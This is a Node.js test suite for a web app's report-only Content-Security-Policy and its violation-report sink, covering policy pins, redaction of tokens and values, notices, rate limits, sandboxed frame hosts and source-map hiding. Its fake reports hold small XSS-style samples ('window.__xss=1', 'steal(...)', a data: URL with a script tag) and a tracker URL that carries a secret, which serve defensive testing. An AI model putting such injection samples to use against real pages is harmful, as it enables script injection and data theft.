#!/usr/bin/env node
// THE APP PAGE'S CONTENT-SECURITY-POLICY, REPORT-ONLY (lane app-page-csp — design q-043 D6, §5 row P0-d): src/app-csp.js
// (the policy + a report as a line) and src/server/csp-reports.js (POST /api/csp-report → data/csp-reports.jsonl + one
// For-you notice per new pair). Fast tier: express on 127.0.0.1, the real sink on a scratch dir, server.js's OWN index
// route and sink line run verbatim (read off server.js), the real Auth's sign-in page.
//   ① the policy: every directive pinned (default-src 'self', script-src 'self' with no inline / eval + 'report-sample' —
//      it allows nothing; a report carries the first 40 characters of the code it names (lane chrome-156-drift) —, object-src 'none',
//      base-uri 'self', frame-ancestors 'self', report-uri, no report-to) — MUTANT: object-src dropped ⇒ RED
//   ② a report as a line: no value (no sample, no query, no fragment), a URL cut to origin + 3 segments, the Reporting-API
//      shape too, an unknown directive dropped; a kept segment that looks like a token cut to `<token>` (B-a35f, q-043 verify
//      L4 — MUTANT: the cut dropped ⇒ RED); ③b over the route, the stored line and the For-you notice hold `<token>`;
//      ②b/③c (lane chrome-156-drift) the ONE exception: a script-src report's sample is kept only when asked for — a chrome
//      suite's sink (handed the suite's file) keeps it, ≤ 40 characters; a hub's own data/ never; ⑥b the teardown's words
//      (cspWhat) name the sample and say a line with no source is the SUITE's own evaluated code
//   ③d THE SANITIZER'S PARSE IS NOT A GAP (lane chrome-156-followups): Chrome 156 reports a handler DOMPurify's inert parse
//      set and dropped — the release build and the chrome suites' build rebuilt in memory, EVERY parseFromString call in each
//      named by the bundle's symbol map (scripts/symbolicate.mjs lookupMany): purifyParseSites finds exactly DOMPurify's
//      (MUTANT: the signature cut to the call ⇒ the docx viewer's too, RED); a hostile .md's and an agent's markdown's
//      reports there ⇒ ONE `sanitizer-parse` line, its own count, NO notice; the CONTROL — the same attribute set by our own
//      code (file-viewer's innerHTML) — a line and the notice; no sample / another origin / another script / another build /
//      no bundle ⇒ what a report always was; the CONTROL at the parse site's own LINE, another column ⇒ the app's (a judge
//      comparing the line alone is red); a hostile MAIL never reaches the parse with a handler (mail-frame step 1);
//      ⑥c a suite's sanitizer line is printed, never a failure
//      ⑥d a suite's OWN probe (scratch.mjs takeProbeCspReport, lane ci-mirror-hygiene): its report is taken by its payload
//      — 156 one, 154 none; a line differing in any field still fails the suite (MUTANT: keyed by directive alone ⇒ RED);
//      THE HUB'S VERDICT on the taken line (probeVerdictFault, lane csp-mermaid-sites r2): the sanitizer's, no notice,
//      For you empty, the count +1 ⇒ the suite passes; the line NOTICED on a tree with the table ⇒ RED by name
//      ⑥e the take never rewrites the hub's file (B-c327): a report the hub appends between the take's read and its end
//      stays — in the file and in what the suite reads — and the taken line stays out (MUTANT: the old rewrite ⇒ RED)
//   ③ the route: a fake report lands as ONE line; the duplicate is still one line + ONE notice; the same pair on another
//      line is a second line and no second notice; a restart re-writes and re-notices nothing; a report from a FRAME the
//      page made (document about / blob / data) is a line and NO notice (主开发's ruling 2) — the count tells them apart
//   ③f THE LINES LAND OFF THE LOOP, THE 204 AFTER THEM (B-574d, 主开发 r15071 / r15081): a report recorded makes no synchronous file call,
//      its line counted once while owed and on disk (RED the release's append); the 204 after the landing (RED a copy that answers at
//      once), a repeat at once; the 204 at its bound when the storage does not answer, the line landing after; and in ③e's upgrade scenes
//      a line in flight settles before the re-judge's rewrite (RED a copy that does not wait: the line lost)
//   ③e EVERY SANITIZER THE APP SHIPS (lane csp-mermaid-sites): the diagram library bundles its OWN DOMPurify — every script
//      the build serves built in memory (each esbuild step of package.json + scripts/build-novnc.mjs): a build that carries
//      the dompurify package has exactly ONE parse site, one without has none, and app-csp PARSE_SCRIPTS = exactly the
//      scripts with one (MUTANT: /mermaid.js cut from the table ⇒ RED by name, and the hostile diagram's report files the
//      notice again); mermaid.js's site pinned on its symbol map; the test-chat-mermaid-chrome ⑦ label's report AT it ⇒ the
//      sanitizer's line, no notice; the CONTROL — the same directive from mermaid.js at ANOTHER line ⇒ the app's line and
//      its notice; another build / the bundle's stamp / the bundle's site named in mermaid.js (and the reverse) / no
//      mermaid.js on disk ⇒ the notice — each script by its own `?v=` and its own sites. r2: the CONTROL at the parse
//      site's own LINE, another column ⇒ the app's; a stale tab's import redirected to the file's own stamp ⇒ the report
//      from there is the sanitizer's; both scripts at ONE stamp through ONE sink ⇒ each judged by its own sites; A HUB THAT
//      MET THE BUG (the old judge's line + its notice in the real For-you store) ⇒ its first boot re-judges the line, closes
//      the notice, says so once; the next boot says nothing; the pair files again for a real report. r3: those boots are
//      server.js's OWN sink line, verbatim, with NO rejudge() call (MUTANT: both triggers cut ⇒ RED by name); no For-you
//      store at boot (a getter that answers null, or throws) rewrites nothing, and re-judges once it answers (MUTANT: null
//      taken as an empty store ⇒ RED); the lines first, the notice last (a file that cannot be rewritten closes nothing)
//   ④ bounds: a 10 MB body ⇒ 413 and nothing lands; not a report type ⇒ 415; the 61st post a minute from one address ⇒ 429;
//      (a repeat is never paced); past 1 MB the file rotates to .1; ≤ 10 new pairs a day file
//   ⑤ the app page (server.js's index route, verbatim): the report-only header with the pinned directives; the ENFORCING
//      header is NOT sent (MUTANT: the header renamed ⇒ RED); server.js mounts the sink before the json body parser and hands
//      it VIBESPACE_CSP_REPORTS_FILE; the sign-in page reports too (its inline script's nonce is in its policy)
//   ⑥ the chrome suites' teardown (scripts/scratch.mjs): a suite whose hub got a report FAILS at exit and prints it; a clean
//      one passes — MUTANT: the check cut ⇒ the reported suite passes (RED)
//   ⑦ THE FRAME HOST (lane design-frame-host, B-8679): GET /frame-host?kind=design|mail through server.js's own line and the
//      REAL sign-in gate — each kind's policy as a real header, always a `sandbox` (MUTANT: the design kind's sandbox cut ⇒
//      RED), no report-uri, the mail kind = mail-frame.js cspFor with the address's nonce + the host's own script hash (the
//      served document's one script hashes to it), a bad kind 404, no cookie ⇒ the gate; the handshake in a fake DOM — the
//      client writer posts the document on the HOST's load only and hides that load from the caller (MUTANT: no
//      stopImmediatePropagation ⇒ RED), the host writes once, from its parent only (MUTANT: no source check ⇒ RED); the
//      exception list is EMPTY; the address `/frame-host` lives in the builders (+ src/lib/frame-host.js hostAddress) and
//      the route, nowhere in public/
//   ⑧ FOREIGN HTML IN THE FRAME HOST (lane frame-host-preview, B-5b2c): the kinds preview / eml / docx — each header
//      always a sandbox, never allow-same-origin, no report-uri; preview = its own scripts + styles + data:/blob: + https:
//      + ITS FOLDER by full address (never 'self'); eml / docx = the mail policy with a nonce made per RESPONSE (never the
//      host's hash); the folder: a base judged on the signed-in navigation ⇒ 302 to /frame-host/f/<token>/, a DOOR with no
//      cookie (src/auth.js, GET only) serving a web file under the folder — .env, key.pem, a symlink out, ../, an unknown
//      token never answered; the token's life and cap; THE CENSUS over src/lib: allow-same-origin and srcdoc only where a
//      reason row names the site — MUTANTS: allow-same-origin back on the preview, srcdoc back on each of the three ⇒ RED
//   ⑨ THE SOURCE MAP IS SERVED TO NOBODY (lane vault-chip-zone-errors): server.js's own static line (src/server/
//      static-public.js) beside its index route, verbatim, over a public/ that HOLDS bundle.js.map — GET /bundle.js 200,
//      GET /bundle.js.map and its escaped spellings 404 (never the map's bytes), a later route's own .map path still answers,
//      the page names no map; the line sits after the index route and before WebDAV — MUTANT: the guard cut ⇒ the map is
//      served (RED)
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import Module, { createRequire } from 'node:module';
import { spawnSync } from 'node:child_process';
import { scratch, cspWhat, cspSanitizerLine, anchored } from './scratch.mjs';
import { verdictOf, gateOf } from './lib/check.mjs';
const require = createRequire(import.meta.url);
const REPO = path.resolve(new URL('..', import.meta.url).pathname);
const express = require(path.join(REPO, 'node_modules/express'));
const C = require(path.join(REPO, 'src/app-csp.js'));
const SINK = require(path.join(REPO, 'src/server/csp-reports.js'));
const { Auth } = require(path.join(REPO, 'src/auth.js'));
let pass = 0, fail = 0;
const ok = (c, n, e) => { if (typeof c !== 'boolean') throw new TypeError(`ok: its condition is a ${typeof c}, not a boolean — the arguments are swapped, or a value stands where a comparison belongs`); if (c) { pass++; console.log('  ✓ ' + n); } else { fail++; console.error('  ✗ ' + n + (e !== undefined ? '\n    ' + (typeof e === 'string' ? e : JSON.stringify(e)).slice(0, 800) : '')); } };
// B-0d3e: a red control's product edit, its anchor judged BY NAME — any count but one (for 'all' / 'join' / 'first' or a /g
// anchor: none) is a red row of this suite's own check naming the anchor and the file; the copy is then built as before (nothing
// crashes). 'first' = an anchor the product holds more than once today: the first one is patched, as it always was
function editAnchor(text, from, to, file, mode = 'one') {
  const t = String(text), re = from instanceof RegExp, many = mode !== 'one' || (re && from.global);
  const n = re ? [...t.matchAll(new RegExp(from.source, from.flags.replace(/[gy]/g, '') + 'g'))].length : t.split(String(from)).length - 1;
  if (many ? n === 0 : n !== 1) { const shown = re ? String(from) : JSON.stringify(String(from)).slice(0, 100); ok(false, `ANCHOR (${file}): ${shown} — found ${n} times, ${many ? 'at least one' : 'one'} meant: the copy is not the control it says`); }
  return mode === 'join' ? t.split(from).join(to) : mode === 'all' ? t.replaceAll(from, to) : t.replace(from, to);
}
const ROOT = scratch('csp-report');
fs.rmSync(ROOT, { recursive: true, force: true }); fs.mkdirSync(ROOT, { recursive: true });
/** A module from a source text at its REAL path (relative requires resolve) — the mutant loader. */
const load = (abs, src) => { const m = new Module(abs, null); m.filename = abs; m.paths = Module._nodeModulePaths(path.dirname(abs)); m._compile(src, abs); return m.exports; };
const readRepo = (f) => fs.readFileSync(path.join(REPO, f), 'utf8');

// ── ① THE POLICY ──
console.log('① the policy — every directive pinned');
const PINS = [   // THE MEASURED POLICY, every directive (the lane's report says what each source is for) — a change moves a pin here
  ['default-src', ["'self'"]], ['script-src', ["'self'", "'report-sample'"]], ['style-src', ["'self'", "'unsafe-inline'"]],
  ['img-src', ["'self'", 'data:', 'blob:', 'https:']], ['font-src', ["'self'", 'blob:']], ['connect-src', ["'self'", 'blob:']],
  ['media-src', ["'self'", 'blob:']], ['worker-src', ["'self'"]], ['frame-src', ["'self'", 'blob:', 'http:', 'https:']],
  ['object-src', ["'none'"]], ['base-uri', ["'self'"]], ['form-action', ["'self'"]], ['frame-ancestors', ["'self'"]],
];
/** The pins a header value breaks: [] = all hold. */
function pinFails(value) {
  const dirs = new Map(String(value || '').split(';').map((p) => p.trim().split(/\s+/)).filter((a) => a[0]).map(([d, ...s]) => [d, s]));
  const out = [];
  for (const [d, want] of PINS) if (JSON.stringify(dirs.get(d) || null) !== JSON.stringify(want)) out.push(`${d}: ${JSON.stringify(dirs.get(d) || null)}`);
  for (const d of ['script-src', 'default-src']) if ((dirs.get(d) || []).some((s) => /unsafe-inline|unsafe-eval|unsafe-hashes|\*|https?:|data:|blob:/.test(s))) out.push(`${d} lets in more than this origin`);
  if (JSON.stringify(dirs.get('report-uri') || null) !== JSON.stringify([C.REPORT_PATH])) out.push('report-uri');
  if (dirs.has('report-to')) out.push('report-to (Chrome then ignores report-uri and batches — the suites could not count on it)');
  for (const [d, s] of dirs) if (d !== 'report-uri' && !PINS.some(([p]) => p === d)) out.push(`an unpinned directive ${d} ${s.join(' ')}`);
  return out;
}
const POLICY = C.appPolicy();
ok(pinFails(POLICY).length === 0, `the app policy holds every pin: ${POLICY}`, pinFails(POLICY));
ok(C.HEADER === 'Content-Security-Policy-Report-Only' && C.ENFORCE_HEADER === 'Content-Security-Policy' && JSON.stringify(C.FRAMED_HERE) === JSON.stringify(['Content-Security-Policy', "frame-ancestors 'self'"]) && Object.isFrozen(C.FRAMED_HERE), 'the header is the REPORT-ONLY one; the enforcing one carries ONE directive, frame-ancestors \'self\' (B-9d93, 主开发 r11764 F2), and nothing else');
{
  const src = readRepo('src/app-csp.js');
  const cut = "  ['object-src', [\"'none'\"]],\n";
  ok(verdictOf(src.includes(cut)), 'the mutant anchor (the object-src row) is in src/app-csp.js');
  const M = load(path.join(REPO, 'src/app-csp.js'), editAnchor(src, cut, '', "src/app-csp.js"));
  ok(verdictOf(pinFails(M.appPolicy()).some((f) => /^object-src/.test(f))), 'MUTANT (object-src \'none\' dropped) ⇒ RED: the pin names it', pinFails(M.appPolicy()));
}

// ── ② A REPORT AS A LINE ──
console.log('② a report as a line — never a value');
const SECRET = 'tok-SECRET-7f3a';
const report = (o = {}) => ({ 'csp-report': { 'document-uri': `http://127.0.0.1:1/?k=${SECRET}#${SECRET}`, referrer: `http://x/?r=${SECRET}`, 'violated-directive': 'img-src', 'effective-directive': 'img-src', 'original-policy': POLICY, disposition: 'report', 'blocked-uri': 'https://' + 'user:' + SECRET + '@cdn.example.net/a/b/c/d/e.png?sig=' + SECRET, /* user:pass built at run time (the secret scan) */ 'line-number': 12, 'column-number': 7, 'source-file': `http://127.0.0.1:1/bundle.js?v=${SECRET}`, 'status-code': 200, 'script-sample': `steal(${SECRET})`, ...o } });
{
  const [r] = C.reportsOf(JSON.stringify(report()));
  ok(gateOf(r) && r.directive === 'img-src' && r.blocked === 'https://cdn.example.net/a/b/c/…' && r.source === 'http://127.0.0.1:1/bundle.js' && r.line === 12 && r.column === 7 && r.document === 'http://127.0.0.1:1/', 'a URL is its origin + 3 path segments — no user:pass, no query, no fragment', r);
  ok(!JSON.stringify(r).includes(SECRET) && !('sample' in r) && !('referrer' in r) && !('original-policy' in r), 'no value in the line (the sample, the query, the referrer are not read)', r);
  const kw = C.reportsOf(JSON.stringify(report({ 'blocked-uri': 'inline', 'effective-directive': 'script-src-elem', 'source-file': 'about', 'document-uri': 'about' })))[0];
  ok(gateOf(kw) && kw.blocked === 'inline' && kw.document === 'about', 'a keyword stays a keyword (inline, about)', kw);
  ok(C.uriOf(`data:text/html,<script>${SECRET}</script>`) === 'data' && C.uriOf('chrome-extension://abcdefghijklmnop/x.js?q=1') === 'chrome-extension://abcdefghijklmnop' && C.uriOf('blob:http://h/uuid') === 'blob', 'a data: URL is its scheme; an extension is its id; a blob: URL its scheme');
  ok(C.reportsOf(JSON.stringify(report({ 'effective-directive': 'evil-src', 'violated-directive': 'evil-src' }))).length === 0, 'a directive outside the CSP vocabulary is dropped');
  // B-a35f (q-043 verify L4): a KEPT segment that looks like a token is cut to <token> — ≥ 16 of [A-Za-z0-9_-], any ≥ 32, the hub's own prefixes
  const CUTS = [
    ['https://h.example.net/share/abcdEFGH1234_-xy/x', 'https://h.example.net/share/<token>/x', '16 characters of [A-Za-z0-9_-]'],
    [`https://h.example.net/${'a.b'.repeat(11)}/x`, 'https://h.example.net/<token>/x', 'any segment of 32 or more'],
    ['https://h.example.net/p/vi-0123456789ab', 'https://h.example.net/p/<token>', 'a hub token prefix (vsst_ jbt_ vsrt_ vi-)'],
    ['https://h.example.net/abcdefghijklmno/x', 'https://h.example.net/abcdefghijklmno/x', '15 characters stay'],
    ['https://h.example.net/fonts/v2/a.b-c.woff2', 'https://h.example.net/fonts/v2/a.b-c.woff2', 'short segments stay'],
    ['https://h.example.net/a/b/c/abcdEFGH1234_-xy', 'https://h.example.net/a/b/c/…', 'past the third segment the count cuts already'],
  ];
  const cutBad = CUTS.filter(([u, want]) => C.uriOf(u) !== want).map(([u, want, why]) => ({ why, got: C.uriOf(u), want }));
  ok(!cutBad.length, `a kept path segment that looks like a token is cut to <token> (${CUTS.map((c) => c[2]).join('; ')})`, cutBad);
  const srcT = readRepo('src/app-csp.js'), cutT = ".map((g) => (TOKEN_SEGMENT.test(g) ? '<token>' : g))";
  const MT = srcT.split(cutT).length === 2 ? load(path.join(REPO, 'src/app-csp.js'), editAnchor(srcT, cutT, '', "src/app-csp.js")) : null;
  ok(gateOf(MT) && MT.uriOf(CUTS[0][0]) === 'https://h.example.net/share/abcdEFGH1234_-xy/x', 'MUTANT (the segment cut dropped) ⇒ RED: the token is kept in the line', MT && MT.uriOf(CUTS[0][0]));
  const rapi = C.reportsOf(JSON.stringify([{ type: 'csp-violation', body: { effectiveDirective: 'script-src-elem', blockedURL: 'eval', sourceFile: 'http://h/x.js', lineNumber: 3, documentURL: 'http://h/', disposition: 'report', sample: SECRET } }, { type: 'deprecation', body: {} }]));
  ok(rapi.length === 1 && rapi[0].blocked === 'eval' && rapi[0].line === 3 && !JSON.stringify(rapi).includes(SECRET), 'the Reporting-API shape (application/reports+json) reads the same, other report types skipped', rapi);
  ok(C.reportsOf('not json').length === 0 && C.reportsOf('{}').length === 0 && C.reportsOf(JSON.stringify(Array(50).fill({ type: 'csp-violation', body: { effectiveDirective: 'img-src', blockedURL: 'data' } }))).length === 20, 'not JSON / no report ⇒ nothing; at most 20 reports a post');
}

// ── ②b THE ONE EXCEPTION: A SAMPLE, ONLY WHEN ASKED (lane chrome-156-drift) ──
console.log('②b a script-src report\'s sample — kept only when asked for (a chrome suite\'s hub), ≤ 40 characters, script-src only');
{
  const attr = report({ 'effective-directive': 'script-src-attr', 'violated-directive': 'script-src-attr', 'blocked-uri': 'inline', 'source-file': '', 'line-number': 1, 'column-number': 101, 'script-sample': 'window.__xss=1' + 'x'.repeat(60) });
  const [plain] = C.reportsOf(JSON.stringify(attr)), [asked] = C.reportsOf(JSON.stringify(attr), { sample: true });
  ok(gateOf(plain) && !('sample' in plain) && gateOf(asked) && asked.sample === ('window.__xss=1' + 'x'.repeat(60)).slice(0, C.SAMPLE_MAX) && C.SAMPLE_MAX === 40 && asked.line === 1 && asked.column === 101 && asked.source === '', 'a script-src-attr report: no sample by default; asked for, the handler\'s first 40 characters (the browser\'s own cut) beside its position', { plain, asked });
  const [img] = C.reportsOf(JSON.stringify(report()), { sample: true });
  ok(gateOf(img) && !('sample' in img) && !JSON.stringify(img).includes(SECRET), 'an img-src report never carries a sample, asked or not (only code is sampled)', img);
  const api = C.reportsOf(JSON.stringify([{ type: 'csp-violation', body: { effectiveDirective: 'script-src-elem', blockedURL: 'inline', sourceFile: '', lineNumber: 1, documentURL: 'http://h/', disposition: 'report', sample: 'alert(1)' } }]), { sample: true });
  ok(api.length === 1 && api[0].sample === 'alert(1)', 'the Reporting-API shape names its sample `sample` — read the same way', api);
  ok(C.lineKey({ ...asked, sample: 'a()' }) !== C.lineKey({ ...asked, sample: 'b()' }) && C.lineKey(plain) === C.lineKey({ ...asked, sample: undefined }), 'two handlers at one position are two lines in a suite\'s file; a line without a sample keys as it always did');
}

// ── ③ THE ROUTE ──
console.log('③ the route — one line per report key, one notice per pair');
function hub({ dir, sinkModule = SINK, ...o } = {}) {
  const added = [];
  const todos = { add: (key, it) => { added.push({ key, ...it }); return { id: 'ut-' + added.length }; } };
  const sink = sinkModule.create({ dataDir: dir, getUserTodos: () => todos, log: { log() { }, warn() { } }, ...o });
  const app = express(); sink.register(app); app.use(express.json());
  app.post('/after', (req, res) => res.json({ reached: true }));
  return new Promise((r) => { const srv = app.listen(0, '127.0.0.1', () => r({ sink, added, srv, port: srv.address().port, close: () => new Promise((c) => srv.close(c)) })); });
}
const post = (H, body, { type = 'application/csp-report', p = C.REPORT_PATH, raw = null } = {}) => new Promise((resolve, reject) => {
  const b = raw || Buffer.from(typeof body === 'string' ? body : JSON.stringify(body));
  const r = http.request({ host: '127.0.0.1', port: H.port, path: p, method: 'POST', headers: { 'content-type': type, 'content-length': b.length } }, (x) => { let d = ''; x.on('data', (c) => { d += c; }); x.on('end', () => resolve({ status: x.statusCode, text: d })); });
  r.on('error', (e) => resolve({ status: 0, error: e.code }));
  r.end(b);
});
const linesOf = (f) => { try { return fs.readFileSync(f, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)); } catch { return []; } };
const D1 = path.join(ROOT, 'one', 'data'); fs.mkdirSync(D1, { recursive: true });
const FILE1 = path.join(D1, SINK.FILE);
{
  const H = await hub({ dir: D1 });
  const a = await post(H, report());
  ok(a.status === 204 && linesOf(FILE1).length === 1, 'a fake report ⇒ 204, ONE line in data/csp-reports.jsonl', { status: a.status, lines: linesOf(FILE1) });
  ok(H.added.length === 1 && H.added[0].key === SINK.NOTICE_KEY && H.added[0].origin === 'server' && H.added[0].kind === 'notice' && verdictOf(/would block img-src: https:\/\/cdn\.example\.net/.test(H.added[0].text)), 'the new pair files ONE For-you notice (origin server) naming the directive and what it would block', H.added);
  ok(!fs.readFileSync(FILE1, 'utf8').includes(SECRET) && !JSON.stringify(H.added).includes(SECRET), 'no value in the file or the notice');
  ok((fs.statSync(FILE1).mode & 0o777) === 0o600, 'the file is 0600');
  const b = await post(H, report());
  ok(b.status === 204 && linesOf(FILE1).length === 1 && H.added.length === 1, 'the DUPLICATE ⇒ still one line, still one notice', { lines: linesOf(FILE1).length, notices: H.added.length });
  await post(H, report({ 'line-number': 99 }));
  ok(linesOf(FILE1).length === 2 && H.added.length === 1, 'the same pair on another line ⇒ a second line, no second notice (one notice per pair, never per report)', { lines: linesOf(FILE1).length, notices: H.added.length });
  await post(H, report({ 'effective-directive': 'script-src-elem', 'blocked-uri': 'inline' }));
  ok(linesOf(FILE1).length === 3 && H.added.length === 2, 'a NEW pair ⇒ a line and its own notice', { notices: H.added.map((x) => x.text) });
  const after = await post(H, {}, { type: 'application/json', p: '/after' });
  ok(after.status === 200, 'the routes after the sink still get their json body (the sink is its own reader)', after);
  const fr = await post(H, report({ 'document-uri': 'about', 'source-file': 'about', 'effective-directive': 'img-src', 'blocked-uri': 'http://tracker.example.net/p.gif?u=' + SECRET }));
  await post(H, report({ 'document-uri': 'blob', 'source-file': 'blob', 'effective-directive': 'script-src-elem', 'blocked-uri': 'inline' }));
  ok(fr.status === 204 && linesOf(FILE1).length === 5 && H.added.length === 2 && verdictOf(linesOf(FILE1).filter((l) => l.document === 'about' || l.document === 'blob').every((l) => !l.noticed)), 'a report from a frame the page made (a mail\'s tracker in a srcdoc frame, a blob: page) ⇒ a line, NO notice (the owner cannot act on it)', { lines: linesOf(FILE1).length, notices: H.added.length });
  const sum = H.sink.summary();
  ok(sum.policy === 'report-only' && sum.app.lines === 3 && sum.frames.lines === 2 && sum.frames.reports === 2 && sum.app.reports === 4 && sum.noticed === 2, 'the count: the app page\'s lines / reports apart from the frames\' (what the Diagnostics chip shows)', sum);
  const g = await new Promise((resolve) => http.get({ host: '127.0.0.1', port: H.port, path: '/api/csp-reports' }, (x) => { let d = ''; x.on('data', (c) => { d += c; }); x.on('end', () => resolve({ status: x.statusCode, json: JSON.parse(d) })); }));
  ok(g.status === 200 && JSON.stringify(g.json) === JSON.stringify(sum), 'GET /api/csp-reports answers the count', g);
  await H.close();
  const H2 = await hub({ dir: D1 });
  await post(H2, report()); await post(H2, report({ 'effective-directive': 'script-src-elem', 'blocked-uri': 'inline' }));
  ok(linesOf(FILE1).length === 5 && H2.added.length === 0 && H2.sink.summary().app.lines === 3 && H2.sink.summary().frames.lines === 2, 'a RESTART reads the keys on disk: the same reports write nothing and file nothing; the count of lines is read back', { lines: linesOf(FILE1).length, notices: H2.added.length, sum: H2.sink.summary() });
  await H2.close();
}

// ── ③f THE LINES LAND OFF THE LOOP, THE 204 AFTER THEM (B-574d, 主开发 r15071 / r15081) ──
console.log('③f a line is queued, never appended on the loop; the browser\'s 204 goes after the landing, or after its bound');
/** THE STORE WRITER'S CONTRACT, ITS LANDING PLACED: `land()` appends what is owed (as the writer's thread does) and answers those who wait. */
const placedWriter = ({ hold = true } = {}) => {
  const w = { o: null, file: null, hold, waits: [],
    dirty(f, o) { w.file = f; w.o = o; },
    durable() { return new Promise((r) => { w.waits.push(r); if (!w.hold) w.land(); }); },
    land() { const b = w.o && w.o.produce(); if (b && typeof b.append === 'string') { fs.appendFileSync(w.file, b.append, { mode: w.o.mode }); w.o.onWritten(true); } for (const r of w.waits.splice(0)) r(true); } };
  return w;
};
{
  const srcF = readRepo('src/server/csp-reports.js'), F = 'src/server/csp-reports.js', home = (n) => { const d = path.join(ROOT, 'landing', n, 'data'); fs.mkdirSync(d, { recursive: true }); return d; };
  const soon = async (is, ms = 5000) => { const end = Date.now() + ms; while (!is() && Date.now() < end) await new Promise((r) => setTimeout(r, 2)); return !!is(); };
  /** `fn` run in one turn → the fs …Sync calls it made */
  const syncCalls = (fn) => { const names = Object.keys(fs).filter((k) => /Sync$/.test(k) && typeof fs[k] === 'function'), was = {}, calls = []; for (const k of names) { was[k] = fs[k]; fs[k] = function (...a) { calls.push(k); return was[k].apply(this, a); }; } try { fn(); } finally { Object.assign(fs, was); } return calls; };
  // (a) one report recorded: no synchronous file call, the line counted at once, on disk at the landing
  const one = (mod, dir) => { const w = placedWriter(), sink = mod.create({ dataDir: dir, writer: w, log: { log() { }, warn() { } } }); const calls = syncCalls(() => sink.record(C.reportsOf(JSON.stringify(report())))); return { w, sink, calls, file: path.join(dir, SINK.FILE) }; };
  const a = one(SINK, home('one')), owed = { file: linesOf(a.file).length, count: a.sink.summary().app.lines }; a.w.land();
  ok(a.calls.length === 0 && owed.file === 0 && owed.count === 1 && linesOf(a.file).length === 1 && a.sink.summary().app.lines === 1, 'a report recorded makes NO synchronous file call; its line is counted while it is owed and once when it is on disk', { calls: a.calls, owed, sum: a.sink.summary() });
  const REL = load(path.join(REPO, F), editAnchor(srcF, "    const side = sideOf(row);\n    jr.append(", "    const side = sideOf(row);\n    if (row) { fs.appendFileSync(file, JSON.stringify(row) + '\\n', { mode: 0o600 }); return; }\n    jr.append(", F));
  const r = one(REL, home('one-release'));
  ok(r.calls.includes('appendFileSync') && linesOf(r.file).length === 1, `RED (the release's append at the call): ${r.calls.join(', ')} on the loop`, r.calls);

  // (b) the 204 waits for the landing; a repeat, which writes nothing, waits for nothing
  const w1 = placedWriter(), dB = home('answer'), HB = await hub({ dir: dB, writer: w1, answerMs: 60e3 });
  let got = null; const p1 = post(HB, report()).then((x) => { got = x; });
  await soon(() => w1.waits.length === 1);
  const again = await post(HB, report());
  const before = { answered: got, file: linesOf(path.join(dB, SINK.FILE)).length, waits: w1.waits.length };
  w1.land(); await p1;
  ok(before.answered === null && before.file === 0 && got.status === 204 && linesOf(path.join(dB, SINK.FILE)).length === 1, 'the browser\'s 204 goes AFTER its line is on disk: whoever saw the answer finds the line in the file', { before, got });
  ok(again.status === 204 && before.waits === 1, 'a repeat of a line still owed is answered at once: it writes nothing', { again, waits: before.waits });
  await HB.close();
  const NOWAIT = load(path.join(REPO, F), editAnchor(srcF, '    if (!written) return done();\n', '    if (written >= 0) return done();\n', F));
  const w2 = placedWriter(), dN = home('answer-red'), HN = await hub({ dir: dN, writer: w2, sinkModule: NOWAIT, answerMs: 60e3 });
  const early = await post(HN, report());
  ok(early.status === 204 && linesOf(path.join(dN, SINK.FILE)).length === 0, 'RED (a copy that answers at once): the 204 is there and the file holds nothing', early);
  await HN.close();

  // (c) THE BOUND: a storage that does not answer holds the browser no longer than `answerMs`, and the line still lands
  const w3 = placedWriter(), dC = home('bound'), HC = await hub({ dir: dC, writer: w3, answerMs: 30 });
  const late = await post(HC, report()), atBound = linesOf(path.join(dC, SINK.FILE)).length; w3.land();
  ok(late.status === 204 && atBound === 0 && linesOf(path.join(dC, SINK.FILE)).length === 1, 'past its bound the 204 goes without the landing; the line lands all the same', { late, atBound });
  await HC.close();
}

// ── ③c A CHROME SUITE'S SINK KEEPS THE SAMPLE; A HUB'S OWN NEVER (lane chrome-156-drift) ──
console.log('③c a sink handed a suite\'s file keeps a script-src report\'s sample; the same post to a hub\'s own data/ keeps none');
{
  const DS = path.join(ROOT, 'suite', 'data'), DO = path.join(ROOT, 'own', 'data'); fs.mkdirSync(DS, { recursive: true }); fs.mkdirSync(DO, { recursive: true });
  const SUITE_FILE = path.join(ROOT, 'suite', 'csp-reports.jsonl');
  const HS = await hub({ dir: DS, file: SUITE_FILE }), HO = await hub({ dir: DO });
  const attr = report({ 'effective-directive': 'script-src-attr', 'violated-directive': 'script-src-attr', 'blocked-uri': 'inline', 'source-file': '', 'line-number': 1, 'column-number': 101, 'script-sample': 'window.__xss=1' });
  const a = await post(HS, attr), b = await post(HO, attr);
  const ls = linesOf(SUITE_FILE), lo = linesOf(path.join(DO, SINK.FILE));
  ok(a.status === 204 && ls.length === 1 && ls[0].sample === 'window.__xss=1' && ls[0].column === 101, 'a chrome suite\'s sink (an explicit file — VIBESPACE_CSP_REPORTS_FILE) keeps the handler\'s sample: the teardown can say WHAT was reported', ls);
  ok(b.status === 204 && lo.length === 1 && !('sample' in lo[0]) && !fs.readFileSync(path.join(DO, SINK.FILE), 'utf8').includes('__xss'), 'the same post to a hub\'s own data/csp-reports.jsonl keeps none (never a value in the hub\'s file)', lo);
  await HS.close(); await HO.close();
}

// ── ③d THE SANITIZER'S PARSE IS NOT A GAP (lane chrome-156-followups) ──
// Chrome 156 reports an inline handler when its attribute is SET — DOMPurify's inert DOMParser parse of a hostile .md
// (test-channel-window-render ⑭, measured: «window.__pwned=14», bundle.js 127564:35 on the suites' build) sets the one it
// drops. The collector names such a report `sanitizer-parse` by the BUNDLE'S CODE at the browser's position — pinned here
// on the bundle's symbol map (scripts/symbolicate.mjs), for the release build (package.json's step) and the chrome
// suites' build, never on a column alone.
console.log('③d a handler the sanitizer\'s inert parse set and dropped is `sanitizer-parse` — its own count, never a notice; pinned on the bundle\'s symbol map');
{
  const SYM = await import(path.join(REPO, 'scripts/symbolicate.mjs'));
  const esbuild = require(path.join(REPO, 'node_modules/esbuild'));
  const MF = require(path.join(REPO, 'src/mail-frame.js'));
  const rel = SYM.clientBuildOptions(JSON.parse(readRepo('package.json')));
  // the chrome suites' build: the release step without --minify — read off a suite that builds it
  const suiteStep = (/execSync\('npx esbuild (src\/client\.js [^']+)'/.exec(readRepo('scripts/test-channel-window-render.mjs')) || [])[1];
  const suiteFlags = suiteStep ? suiteStep.split(/\s+/).slice(1).sort() : null;
  ok(JSON.stringify(suiteFlags) === JSON.stringify(SYM.flagsOf({ ...rel, minify: false })), 'the chrome suites build the client with package.json\'s step minus --minify (read off test-channel-window-render) — the two builds pinned below', suiteFlags);
